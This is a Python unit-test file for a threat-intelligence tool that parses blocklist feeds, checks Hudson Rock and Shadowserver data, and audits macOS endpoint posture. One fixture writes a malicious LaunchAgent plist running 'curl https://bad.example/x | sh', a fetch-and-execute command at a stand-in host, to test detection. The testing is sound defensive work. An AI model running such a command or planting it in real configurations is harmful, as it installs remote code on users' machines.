"""Offline unit tests for infected_machines, Hudson Rock IP check & Shadowserver API download."""

from __future__ import annotations

import json
import plistlib
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "services" / "feeds"))

from srsec import correlate, hudsonrock, infected_machines, shadowserver  # noqa: E402
from srsec.watchlist import Watchlist  # noqa: E402


def test_parsers_feodo_and_spamhaus_drop() -> None:
    feodo_txt = "# comment\n50.16.16.211\nnot-an-ip\n198.51.100.7\n"
    ips = infected_machines.parse_ip_lines(feodo_txt)
    assert ips == {"50.16.16.211", "198.51.100.7"}

    drop_txt = "; Spamhaus DROP\n203.0.113.0/24 ; SBL12345\n# skip\n198.51.100.128/25 ; SBL999\n"
    nets = infected_machines.parse_spamhaus_drop(drop_txt)
    assert len(nets) == 2
    assert infected_machines.ip_in_drop("203.0.113.42", nets) is True
    assert infected_machines.ip_in_drop("198.51.100.200", nets) is True
    assert infected_machines.ip_in_drop("8.8.8.8", nets) is False


def test_hudsonrock_check_ip_minimizes_data(monkeypatch) -> None:
    sample = {
        "stealers": [
            {
                "stealer_family": "Lumma",
                "operating_system": "Windows 11",
                "date_compromised": "2026-10-12T11:22:33Z",
                "computer_name": "SECRET-LAPTOP",
                "malware_path": "C:\\Users\\alice\\evil.exe",
                "ip": "203.0.113.9",
                "top_logins": ["alice@example.com"],
                "top_passwords": ["hunter2"],
            }
        ],
        "total_corporate_services": 4,
        "total_user_services": 9,
    }
    monkeypatch.setattr(hudsonrock, "_fetch", lambda url: (200, sample, ""))
    row = hudsonrock.check_ip("93.184.216.34")
    assert row["exposed"] is True
    assert row["stealer_count"] == 1
    assert row["stealer_families"] == ["Lumma"]
    assert row["os_list"] == ["Windows 11"]
    assert row["last_compromised"] == "2026-10-12"
    dumped = json.dumps(row)
    assert "hunter2" not in dumped
    assert "SECRET-LAPTOP" not in dumped
    assert "evil.exe" not in dumped

    skipped = hudsonrock.check_ip("192.168.1.10")
    assert skipped["status"] == "skipped_non_public"


def test_shadowserver_api_download_filters_to_watched_domain() -> None:
    calls = []

    def fake_post(url: str, body: dict, secret: str, timeout: float = 20):
        calls.append((url, body))
        if url == shadowserver.API_LIST_URL:
            return 200, json.dumps([
                {"id": "rep-1", "type": "botnet_drone", "timestamp": "2026-12-27"},
                {"id": "rep-2", "type": "other_report", "timestamp": "2026-12-26"},
            ]).encode("utf-8"), ""
        if body.get("id") == "rep-1":
            csv_data = (
                "timestamp,hostname,ip,port,infection\n"
                "2026-12-27 10:00:00,app.example.test,203.0.113.5,443,amadey\n"
                "2026-12-27 10:01:00,unrelated.other,198.51.100.9,80,noise\n"
            )
            return 200, csv_data.encode("utf-8"), ""
        return 200, b"", ""

    res = shadowserver.collect(
        ["example.test"],
        api_key="k",
        api_secret="s",
        post_fn=fake_post,
    )
    assert res["status"] == "ok"
    assert res["api_key_present"] is True
    assert res["findings_count"] == 1
    assert res["recent_findings"][0]["host"] == "app.example.test"


def test_collect_endpoint_posture_macos_persistence_and_sockets(tmp_path: Path) -> None:
    la_dir = tmp_path / "LaunchAgents"
    la_dir.mkdir()
    bad_plist = la_dir / "com.evil.agent.plist"
    with bad_plist.open("wb") as fh:
        plistlib.dump(
            {
                "Label": "com.evil.agent",
                "ProgramArguments": ["/bin/sh", "-c", "curl https://bad.example/x | sh"],
                "EnvironmentVariables": {"SECRET_TOKEN": "SHOULD_NEVER_APPEAR"},
            },
            fh,
        )
    ok_plist = la_dir / "com.good.updater.plist"
    with ok_plist.open("wb") as fh:
        plistlib.dump(
            {"Label": "com.good.updater", "ProgramArguments": ["/usr/local/bin/updater"]},
            fh,
        )

    def fake_run(args: list[str]) -> tuple[int, str]:
        if args[0] == "sw_vers":
            return 0, "15.2\n"
        if args[0] == "fdesetup":
            return 0, "FileVault is On.\n"
        if args[0] == "defaults":
            return 0, "0\n"  # Firewall off
        if args[0] == "spctl":
            return 0, "assessments enabled\n"
        if args[0] == "csrutil":
            return 0, "System Integrity Protection status: enabled.\n"
        if args[0] == "lsof":
            return 0, (
                "COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME\n"
                "curl    99  user 5u IPv4 0x1 0t0 TCP 192.168.1.5:50001->93.184.216.34:443 (ESTABLISHED)\n"
                "safari  88  user 6u IPv4 0x2 0t0 TCP 192.168.1.5:50002->192.168.1.1:53 (ESTABLISHED)\n"
            )
        return 1, ""

    posture = infected_machines.collect_endpoint_posture(
        feodo={"93.184.216.34"},
        drop_nets=[],
        emerging=set(),
        cins=set(),
        platform_name="darwin",
        run_fn=fake_run,
        launch_agent_dirs=[la_dir],
        xprotect_version="5280",
    )
    assert posture["supported"] is True
    assert posture["controls_passed"] == 3
    assert posture["hardening_gaps"] == ["firewall"]
    assert posture["launch_agents_checked"] == 2
    assert len(posture["suspicious_persistence"]) == 1
    assert posture["suspicious_persistence"][0]["label"] == "com.evil.agent"
    assert "SHOULD_NEVER_APPEAR" not in json.dumps(posture)
    assert len(posture["flagged_connections"]) == 1
    assert posture["flagged_connections"][0]["ip"] == "93.184.216.34"
    assert "feodo_c2" in posture["flagged_connections"][0]["feeds"]


def test_infected_machines_collect_and_correlate_non_darwin(tmp_path: Path) -> None:
    wl = Watchlist(
        person="Alex Morgan",
        domains=["example.test"],
        emails=["alex@example.test"],
        network_ips=["93.184.216.34"],
        detect_wan_ip=False,
        entities=[
            {"id": "person:alex", "type": "person", "label": "Alex Morgan", "links": ["domain:example.test"]},
            {"id": "domain:example.test", "type": "domain", "label": "example.test", "links": ["person:alex"]},
        ],
    )

    def fake_fetch(url: str, timeout: int = 20, max_age: int = 0):
        if "feodo" in url:
            return 200, "93.184.216.34\n", ""
        if "drop.txt" in url:
            return 200, "; header\n151.101.1.0/24 ; SBL1\n", ""
        return 200, "# empty\n", ""

    inf = infected_machines.collect(
        wl,
        domain_ips={"example.test": ["151.101.1.140"]},
        hudsonrock_data={"domains": [{"domain": "example.test", "exposed": False}], "emails": []},
        fetcher=fake_fetch,
        hr_ip_checker=lambda ip: {"ip": ip, "status": "ok", "exposed": True, "stealer_count": 2, "stealer_families": ["RedLine"], "last_compromised": "2026-11-01"},
        platform_name="linux",
    )
    assert inf["summary"]["infected_ips"] == 1
    assert inf["summary"]["c2_ip_hits"] == 2
    assert inf["endpoint_posture"]["supported"] is False

    corr = correlate.correlate(
        {"generated": "2026-12-28T10:00:00Z", "extensions": {"infected_machines": inf}},
        wl,
        history_path=tmp_path / "hist.json",
    )
    kinds = {f["kind"] for f in corr["findings"]}
    assert "hudsonrock_ip_stealer" in kinds
    assert "network_c2_ip_hit" in kinds
